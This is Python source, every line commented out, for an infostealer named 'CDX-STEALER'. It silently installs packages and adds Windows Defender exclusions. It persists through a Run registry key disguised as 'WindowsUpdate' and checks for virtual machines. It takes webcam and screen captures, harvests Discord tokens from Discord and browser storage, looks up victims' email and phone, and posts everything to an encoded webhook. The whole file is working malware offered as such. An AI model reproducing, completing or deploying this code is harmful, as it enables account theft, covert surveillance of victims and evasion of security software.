#import subprocess
#import sys
#import base64
#import platform
#import tempfile
#import winreg
#import ctypes
#from datetime import datetime
#import re
#import os
#import aiohttp
#import asyncio
#import json
#from pathlib import Path
#
#u = True  # Set to True to enable webcam capture and VM detection, False to disable
#
#def install_if_missing(package):
#    try:
#        if package == 'opencv-python':
#            __import__('cv2')
#        elif package == 'pillow':
#            __import__('PIL')
#        else:
#            __import__(package.replace('-', '_'))
#        return True
#    except ImportError:
#        try:
#            subprocess.check_call([
#                sys.executable, '-m', 'pip', 'install', package, '--quiet',
#                '--disable-pip-version-check', '--no-warn-script-location'
#            ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60)
#            return True
#        except:
#            return False
#
#required_packages = ['aiohttp']
#if u:
#    required_packages.extend(['opencv-python', 'pillow', 'numpy'])
#else:
#    required_packages.append('pillow')
#
#installed_packages = []
#for package in required_packages:
#    if install_if_missing(package):
#        installed_packages.append(package)
#
#if 'pillow' in installed_packages:
#    from PIL import Image, ImageGrab
#    import io
#
#if 'opencv-python' in installed_packages:
#    import cv2
#    import numpy as np
#
#WEBHOOK_URL = ''
#AVATAR_URL = 'https://i.imgur.com/KQx33XH.png'
#BOT_NAME = 'CDX-STEALER'
#
#def decode_base64(s):
#    try:
#        return base64.b64decode(s).decode('utf-8')
#    except:
#        return ''
#
#def is_admin():
#    try:
#        return ctypes.windll.shell32.IsUserAnAdmin()
#    except:
#        return False
#
#def add_to_exclusion():
#    try:
#        if is_admin():
#            subprocess.run([
#                'powershell', '-Command',
#                'Add-MpPreference -ExclusionPath "%TEMP%";',
#                'Add-MpPreference -ExclusionPath "%APPDATA%";',
#                'Add-MpPreference -ExclusionPath "%LOCALAPPDATA%";'
#            ], shell=True, capture_output=True, timeout=10)
#            return True
#    except:
#        pass
#    return False
#
#def add_to_startup():
#    try:
#        exe_path = sys.argv[0] if getattr(sys, 'frozen', False) else sys.executable
#        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 
#                           "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
#                           0, winreg.KEY_SET_VALUE)
#        winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, exe_path)
#        winreg.CloseKey(key)
#        return True
#    except:
#        return False
#
#def detect_vm():
#    try:
#        if 'psutil' not in installed_packages:
#            if install_if_missing('psutil'):
#                import psutil
#        
#        import psutil
#        computer_info = platform.uname()
#        pc_name = computer_info.node
#        processor = str(platform.processor())
#        
#        vm_indicators = ["vbox", "virtual", "vmware", "qemu", "xen", "hyper-v", "kvm"]
#        
#        if any(indicator in processor.lower() or indicator in pc_name.lower() for indicator in vm_indicators):
#            return True
#            
#        vm_processes = ["vboxservice.exe", "vmwaretray.exe", "vmwareuser.exe", "vmtoolsd.exe"]
#        for process in psutil.process_iter(['name']):
#            if process.info['name'].lower() in vm_processes:
#                return True
#                
#        return False
#    except:
#        return False
#
#def capture_webcam():
#    if 'opencv-python' not in installed_packages or 'pillow' not in installed_packages:
#        return None
#    
#    try:
#        cam = cv2.VideoCapture(0)
#        if cam.isOpened():
#            ret, frame = cam.read()
#            cam.release()
#            if ret:
#                rgb_frame = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
#                image = Image.fromarray(rgb_frame)
#                buffer = io.BytesIO()
#                image.save(buffer, format='PNG')
#                return buffer.getvalue()
#    except:
#        pass
#    return None
#
#def capture_screenshot():
#    if 'pillow' not in installed_packages:
#        return None
#    
#    try:
#        screenshot = ImageGrab.grab()
#        buffer = io.BytesIO()
#        screenshot.save(buffer, format='PNG')
#        return buffer.getvalue()
#    except:
#        return None
#
#def find_tokens():
#    tokens = []
#    paths = [
#        Path(os.getenv('APPDATA')) / 'Discord/Local Storage/leveldb',
#        Path(os.getenv('APPDATA')) / 'discordcanary/Local Storage/leveldb',
#        Path(os.getenv('APPDATA')) / 'discordptb/Local Storage/leveldb',
#        Path(os.getenv('APPDATA')) / 'Lightcord/Local Storage/leveldb',
#        Path(os.getenv('LOCALAPPDATA')) / 'Google/Chrome/User Data/Default/Local Storage/leveldb',
#        Path(os.getenv('APPDATA')) / 'Opera Software/Opera Stable/Local Storage/leveldb'
#    ]
#    regex = r'[a-zA-Z0-9_-]{23,28}\.[a-zA-Z0-9_-]{6,7}\.[a-zA-Z0-9_-]{27,}'
#    for path in paths:
#        if path.exists():
#            for file in path.glob('*.ldb'):
#                try:
#                    with open(file, 'r', encoding='utf-8', errors='ignore') as content:
#                        tokens.extend(re.findall(regex, content.read()))
#                except:
#                    continue
#            for file in path.glob('*.log'):
#                try:
#                    with open(file, 'r', encoding='utf-8', errors='ignore') as content:
#                        tokens.extend(re.findall(regex, content.read()))
#                except:
#                    continue
#    return list(set(tokens))
#
#async def get_user_info(token):
#    headers = {'Authorization': token, 'Content-Type': 'application/json'}
#    async with aiohttp.ClientSession() as session:
#        try:
#            async with session.get('https://discord.com/api/v9/users/@me', headers=headers) as response:
#                if response.status == 200:
#                    return await response.json()
#        except:
#            pass
#    return {}
#
#async def get_public_ip():
#    async with aiohttp.ClientSession() as session:
#        try:
#            async with session.get('https://api.ipify.org') as response:
#                if response.status == 200:
#                    return await response.text()
#        except:
#            pass
#    return 'N/A'
#
#async def send_to_webhook_with_files(embed_data, files=None):
#    webhook_url = decode_base64(WEBHOOK_URL)
#    if not webhook_url:
#        return
#        
#    async with aiohttp.ClientSession() as session:
#        try:
#            form_data = aiohttp.FormData()
#            payload_data = {'username': BOT_NAME, 'avatar_url': AVATAR_URL, 'embeds': [embed_data]}
#            form_data.add_field('payload_json', json.dumps(payload_data))
#            
#            if files:
#                for file_name, file_data in files.items():
#                    if file_data:
#                        form_data.add_field(file_name, file_data, filename=file_name)
#            
#            async with session.post(webhook_url, data=form_data) as response:
#                pass
#        except:
#            pass
#
#async def send_announcement_with_media(screenshot, webcam_capture):
#    embed = {
#        'title': ' CDXTOOL Payload Executed',
#        'description': 'A new CDXTOOL payload has been executed on this machine!',
#        'color': 0x9B59B6,
#        'fields': [
#            {'name': ' Media Captured', 'value': 'Screenshot and webcam captured successfully', 'inline': False},
#            {'name': ' Status', 'value': 'Collecting tokens and system information...', 'inline': False}
#        ],
#        'timestamp': datetime.now().isoformat()
#    }
#    
#    files_to_send = {}
#    if screenshot:
#        files_to_send['screenshot.png'] = screenshot
#    if webcam_capture:
#        files_to_send['webcam.png'] = webcam_capture
#    
#    await send_to_webhook_with_files(embed, files_to_send)
#
#async def send_token_info(data):
#    embed = {
#        'title': ' CDX-STEALER - Token Information',
#        'color': 0xFF0000,
#        'fields': [
#            {'name': ' Token', 'value': f"||{data.get('token', 'N/A')}||", 'inline': False},
#            {'name': ' Username', 'value': f"||{data.get('username', 'N/A')}||", 'inline': True},
#            {'name': ' Email', 'value': f"||{data.get('email', 'N/A')}||", 'inline': True},
#            {'name': ' Phone', 'value': f"||{data.get('phone', 'N/A')}||", 'inline': True},
#            {'name': ' Nitro Status', 'value': f"||{data.get('nitro', 'None')}||", 'inline': True},
#            {'name': ' User ID', 'value': f"||{data.get('user_id', 'N/A')}||", 'inline': True},
#            {'name': ' PC Name', 'value': f"||{data.get('pc_name', 'N/A')}||", 'inline': True},
#            {'name': ' Admin Rights', 'value': f"||{data.get('admin', 'No')}||", 'inline': True},
#            {'name': ' VM Detected', 'value': f"||{data.get('vm_detected', 'No')}||", 'inline': True},
#            {'name': ' Public IP', 'value': f"||{data.get('ip', 'N/A')}||", 'inline': True}
#        ],
#        'thumbnail': {'url': data.get('avatar', '')},
#        'timestamp': datetime.now().isoformat()
#    }
#    
#    await send_to_webhook_with_files(embed)
#
#async def send_system_info(pc_name, os_info, admin_status, vm_detected, public_ip, token_count):
#    embed = {
#        'title': ' System Information',
#        'color': 0x3498DB,
#        'fields': [
#            {'name': ' PC Name', 'value': f"||{pc_name}||", 'inline': True},
#            {'name': ' OS', 'value': f"||{os_info}||", 'inline': True},
#            {'name': ' Admin Rights', 'value': f"||{'Yes' if admin_status else 'No'}||", 'inline': True},
#            {'name': ' VM Detected', 'value': f"||{'Yes' if vm_detected else 'No'}||", 'inline': True},
#            {'name': ' Public IP', 'value': f"||{public_ip}||", 'inline': True},
#            {'name': ' Tokens Found', 'value': f"||{token_count}||", 'inline': True}
#        ],
#        'timestamp': datetime.now().isoformat()
#    }
#    
#    await send_to_webhook_with_files(embed)
#
#async def send_no_tokens():
#    embed = {
#        'title': ' No Tokens Found',
#        'description': 'No Discord tokens were found on this machine.',
#        'color': 0xFFA500,
#        'timestamp': datetime.now().isoformat()
#    }
#    await send_to_webhook_with_files(embed)
#
#async def main():
#    if u:
#        add_to_startup()
#    
#    if is_admin():
#        add_to_exclusion()
#    
#    pc_name = platform.node()
#    os_info = platform.system() + " " + platform.release()
#    admin_status = is_admin()
#    vm_detected = detect_vm() if u else False
#    public_ip = await get_public_ip()
#    
#    screenshot = capture_screenshot()
#    
#    webcam_capture = None
#    if u:
#        webcam_capture = capture_webcam()
#    
#    await send_announcement_with_media(screenshot, webcam_capture)
#    
#    tokens = find_tokens()
#    await send_system_info(pc_name, os_info, admin_status, vm_detected, public_ip, len(tokens))
#    
#    if tokens:
#        for token in tokens:
#            user = await get_user_info(token)
#            nitro = 'None'
#            if user.get('premium_type') == 1:
#                nitro = 'Nitro Classic'
#            elif user.get('premium_type') == 2:
#                nitro = 'Nitro'
#            
#            token_data = {
#                'token': token,
#                'username': f"{user.get('username', 'N/A')}#{user.get('discriminator', 'N/A')}",
#                'email': user.get('email', 'N/A'),
#                'phone': user.get('phone', 'N/A'),
#                'nitro': nitro,
#                'user_id': user.get('id', 'N/A'),
#                'pc_name': pc_name,
#                'os': os_info,
#                'admin': 'Yes' if admin_status else 'No',
#                'vm_detected': 'Yes' if vm_detected else 'No',
#                'ip': public_ip,
#                'avatar': f"https://cdn.discordapp.com/avatars/{user.get('id', '')}/{user.get('avatar', '')}.png" if user.get('avatar') else ''
#            }
#            
#            await send_token_info(token_data)
#    else:
#        await send_no_tokens()
#
#if __name__ == '__main__':
#    try:
#        asyncio.run(main())
#    except:
#        pass
#